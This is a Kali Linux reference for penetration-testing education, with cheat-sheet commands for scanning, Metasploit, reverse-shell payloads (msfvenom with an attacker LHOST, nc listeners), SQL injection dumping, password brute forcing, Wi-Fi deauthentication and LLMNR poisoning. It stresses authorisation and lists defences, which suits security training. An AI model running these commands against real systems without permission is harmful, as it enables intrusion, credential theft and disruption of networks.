# Kali Linux Reference

## What Kali Linux is
Kali Linux is a Debian-based Linux distribution made by Offensive Security (OffSec) for penetration testing, security research, digital forensics and reverse engineering. It ships with hundreds of security tools preinstalled and uses a rolling release model, so updates arrive continuously instead of as big version upgrades. Kali can run installed on bare metal, in a virtual machine (VirtualBox, VMware), from a live USB, inside WSL on Windows (Win-KeX for a desktop), in Docker, on ARM boards such as the Raspberry Pi, and on Android phones through Kali NetHunter. Only use Kali tools against systems you own or have written permission to test; scanning or attacking other systems is illegal in most countries.

## Default login, users and root
Since Kali 2020.1, Kali no longer logs in as root by default. The default user for pre-built VM images and live boot is username kali, password kali. During a normal installation you choose your own username and password. Administrative commands use sudo, for example: sudo apt update. To get a root shell use sudo -i or sudo su. Change the default password straight away with the passwd command, especially on VMs that are reachable on a network.

## Updating Kali and installing tools
Kali uses the APT package manager. Update the package list and upgrade everything with:
sudo apt update && sudo apt full-upgrade -y
Install a single tool with sudo apt install <package>, for example sudo apt install gobuster. Search for packages with apt search <keyword>. Kali groups tools into metapackages: kali-linux-default (the standard tool set), kali-linux-large (more tools), kali-linux-everything (all tools), and topic metapackages such as kali-tools-web, kali-tools-wireless, kali-tools-passwords, kali-tools-forensics and kali-tools-information-gathering. Install one with sudo apt install kali-tools-web. The official repository line in /etc/apt/sources.list is: deb http://http.kali.org/kali kali-rolling main contrib non-free non-free-firmware

## Penetration testing phases
A typical penetration test follows these phases: 1) Planning and scoping: agree on targets, rules of engagement and written authorisation. 2) Reconnaissance (information gathering): passive OSINT with tools like whois, theHarvester, dnsrecon, Amass and Google dorking. 3) Scanning and enumeration: find live hosts, open ports, services and versions with nmap, enumerate web content with gobuster or ffuf, and SMB shares with enum4linux or smbclient. 4) Vulnerability analysis: match service versions to known CVEs with searchsploit, nikto or nmap NSE scripts. 5) Exploitation: gain access with Metasploit, manual exploits or web attacks such as SQL injection. 6) Post-exploitation and privilege escalation: linPEAS, winPEAS, checking sudo -l, SUID binaries and misconfigurations. 7) Reporting: document findings, risk ratings, evidence and remediation advice.

## Nmap: network scanning
Nmap discovers hosts and open ports and identifies services.
Full scan of all ports with service versions and default scripts (the usual first scan in a lab or CTF):
sudo nmap -p- -sV -sC -T4 10.10.10.5 -oN full_scan.txt
Common commands:
- nmap 192.168.1.10 scans the 1000 most common TCP ports.
- nmap -sn 192.168.1.0/24 does host discovery (ping sweep) without a port scan.
- nmap -sV -sC 10.10.10.5 detects service versions (-sV) and runs default NSE scripts (-sC).
- nmap -p- 10.10.10.5 scans all 65535 TCP ports; -p 22,80,443 scans only those ports.
- sudo nmap -sS target runs a SYN (half-open) scan, the default when run as root.
- sudo nmap -sU --top-ports 100 target scans the top 100 UDP ports.
- sudo nmap -O target attempts OS detection; -A enables OS detection, versions, scripts and traceroute.
- -T4 speeds up timing, -Pn skips host discovery (treat host as up), -oN file.txt saves normal output and -oA name saves all formats.
- nmap --script vuln target runs vulnerability-detection NSE scripts.
Defence: firewalls, closing unused services, and IDS tools such as Snort or Suricata detect and limit scans.

## Metasploit Framework
Metasploit is an exploitation framework. Start it with msfconsole (run sudo msfdb init first to set up the PostgreSQL database). Core workflow:
- search <term>, for example search eternalblue, finds modules.
- use exploit/windows/smb/ms17_010_eternalblue selects a module; info shows details.
- show options lists settings; set RHOSTS 10.10.10.5 sets the target and set LHOST <your IP> sets your listener address.
- set PAYLOAD windows/x64/meterpreter/reverse_tcp chooses the payload.
- check tests whether the target looks vulnerable (when the module supports it); run or exploit launches it.
- sessions -l lists sessions; sessions -i 1 interacts with session 1.
Meterpreter commands include sysinfo, getuid, shell, upload, download and hashdump. msfvenom generates standalone payloads, for example: msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o shell.elf. Use exploit/multi/handler to catch reverse shells.

## Web application testing tools
- Burp Suite: an intercepting proxy for web testing. Set the browser proxy to 127.0.0.1:8080, install Burp's CA certificate, then use Proxy to intercept requests, Repeater to modify and resend them, and Intruder for automated payloads. Kali includes the Community Edition.
- OWASP ZAP (zaproxy): a free proxy and automated web vulnerability scanner.
- sqlmap: automates SQL injection detection and exploitation. Example: sqlmap -u "http://target/item.php?id=1" --batch --dbs lists databases; -D dbname --tables lists tables; -T users --dump dumps a table; -r request.txt uses a request saved from Burp.
- gobuster: brute-forces directories and DNS. gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt -x php,txt
- ffuf: fast web fuzzer. ffuf -u http://target/FUZZ -w wordlist.txt
- nikto: web server scanner for dangerous files and outdated software. nikto -h http://target
- wpscan: WordPress scanner. wpscan --url http://target --enumerate u,vp
- whatweb identifies web technologies: whatweb http://target
Defence: input validation, parameterised queries, a web application firewall and keeping CMS plugins updated.

## Password attacks and wordlists
Kali stores wordlists in /usr/share/wordlists. The famous rockyou.txt is compressed at /usr/share/wordlists/rockyou.txt.gz; unpack it with sudo gunzip /usr/share/wordlists/rockyou.txt.gz. SecLists (sudo apt install seclists) adds more lists under /usr/share/seclists.
- John the Ripper: john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt, then john --show hashes.txt. Helper tools like zip2john, ssh2john and unshadow convert files to crackable hashes.
- Hashcat: GPU hash cracking. hashcat -m 0 -a 0 hashes.txt rockyou.txt cracks MD5 with a wordlist. -m sets the hash type (0 = MD5, 100 = SHA1, 1000 = NTLM, 1800 = sha512crypt, 22000 = WPA). Identify hash types with hashid or hash-identifier.
- Hydra: online brute force against login services. hydra -l admin -P rockyou.txt ssh://10.10.10.5 or hydra -l admin -P list.txt 10.10.10.5 http-post-form "/login.php:user=^USER^&pass=^PASS^:Invalid"
- CeWL builds a custom wordlist from a website: cewl http://target -w words.txt
Defence: long unique passwords, account lockout, rate limiting, multi-factor authentication and strong hashing (bcrypt, Argon2).

## Wireless testing with Aircrack-ng
Wireless attacks need a Wi-Fi adapter that supports monitor mode and packet injection. Aircrack-ng suite workflow for WPA/WPA2 on your own network:
1) sudo airmon-ng check kill stops interfering processes; sudo airmon-ng start wlan0 enables monitor mode (interface often becomes wlan0mon).
2) sudo airodump-ng wlan0mon lists nearby networks; sudo airodump-ng -c 6 --bssid <AP MAC> -w capture wlan0mon captures traffic on one network.
3) sudo aireplay-ng --deauth 5 -a <AP MAC> wlan0mon forces clients to reconnect so the 4-way handshake is captured.
4) aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap tries to crack the handshake.
Other tools: wifite automates these steps, and hcxdumptool/hcxpcapngtool capture PMKID for hashcat mode 22000. Restore normal Wi-Fi with sudo airmon-ng stop wlan0mon and sudo systemctl restart NetworkManager. Defence: WPA3, long random passphrases, and disabling WPS.

## Traffic analysis and sniffing
- Wireshark: graphical packet analyser. Useful display filters: http, dns, tcp.port == 443, ip.addr == 10.0.0.5, http.request.method == "POST". Follow a conversation with right-click > Follow > TCP Stream.
- tcpdump: command-line capture. sudo tcpdump -i eth0 -w capture.pcap saves packets; tcpdump -r capture.pcap reads them; sudo tcpdump -i eth0 port 80 filters by port.
- Responder: poisons LLMNR/NBT-NS on Windows networks to capture NTLMv2 hashes. sudo responder -I eth0
- Bettercap: man-in-the-middle framework for ARP spoofing and sniffing on networks you are authorised to test.
Defence: encrypt traffic (TLS, SSH, VPN), disable LLMNR and NBT-NS, and use dynamic ARP inspection on switches.

## Exploit research and privilege escalation
- searchsploit (Exploit-DB offline copy): searchsploit apache 2.4.49 finds exploits; searchsploit -m 50383 copies one to the current folder; searchsploit -u updates the database.
- Linux privilege escalation checks: sudo -l (commands you may run as root), find / -perm -4000 -type f 2>/dev/null (SUID binaries), cron jobs in /etc/crontab, writable files, kernel version with uname -a. linPEAS automates these checks. GTFOBins lists ways to abuse allowed binaries.
- Windows privilege escalation: whoami /priv, systeminfo, winPEAS, and checking unquoted service paths and stored credentials.
- Shells: listen with nc -lvnp 4444; upgrade a basic shell with python3 -c 'import pty; pty.spawn("/bin/bash")'. Serve files to the target with python3 -m http.server 8000.

## Active Directory and SMB tools
- enum4linux / enum4linux-ng: enumerate users, shares and policies over SMB. enum4linux -a 10.10.10.5
- smbclient: smbclient -L //10.10.10.5 -N lists shares anonymously; smbclient //10.10.10.5/share connects.
- NetExec (nxc, successor of CrackMapExec): nxc smb 10.10.10.0/24 -u user -p pass tests credentials across hosts.
- Impacket scripts: impacket-secretsdump, impacket-psexec, impacket-GetUserSPNs (Kerberoasting) and impacket-GetNPUsers (AS-REP roasting).
- BloodHound with a collector (bloodhound-python or SharpHound) maps attack paths in Active Directory.
- evil-winrm opens a remote PowerShell session: evil-winrm -i 10.10.10.5 -u user -p pass

## OSINT and reconnaissance tools
- whois domain.com shows registration details; dig domain.com ANY and host -t mx domain.com query DNS.
- theHarvester -d domain.com -b all collects emails, subdomains and hosts from public sources.
- dnsrecon -d domain.com and dnsenum domain.com enumerate DNS records and attempt zone transfers.
- Amass and subfinder find subdomains.
- Maltego visualises relationships between people, domains and infrastructure.
- recon-ng is a modular reconnaissance framework.
- Shodan (website and CLI) searches internet-connected devices.
Passive reconnaissance does not touch the target directly; active reconnaissance (scanning) does and needs authorisation.

## Forensics and reverse engineering tools
- Autopsy and The Sleuth Kit: disk image analysis.
- Volatility 3: memory dump analysis, for example vol -f memory.raw windows.pslist.
- binwalk: finds and extracts embedded files in firmware (binwalk -e firmware.bin).
- foremost and scalpel: recover deleted files by file signatures.
- exiftool: reads metadata from images and documents.
- strings, file, xxd and hexdump: quick inspection of unknown files.
- Ghidra, radare2 and gdb (with the pwndbg or GEF extensions): reverse engineering and binary debugging.
- steghide and zsteg: steganography, common in CTF challenges.

## Practice legally
Good legal places to practise: TryHackMe and Hack The Box (guided and challenge machines), VulnHub (downloadable vulnerable VMs), OverTheWire (Linux and wargames, start with Bandit), PortSwigger Web Security Academy (free web hacking labs), DVWA, OWASP Juice Shop and Metasploitable 2 (intentionally vulnerable apps to run in your own lab), and picoCTF for beginners. Build a home lab with Kali and target VMs on a host-only or NAT network in VirtualBox or VMware so attacks never reach real networks. Certifications people commonly pursue: CompTIA Security+, eJPT, CEH, PNPT and OSCP.
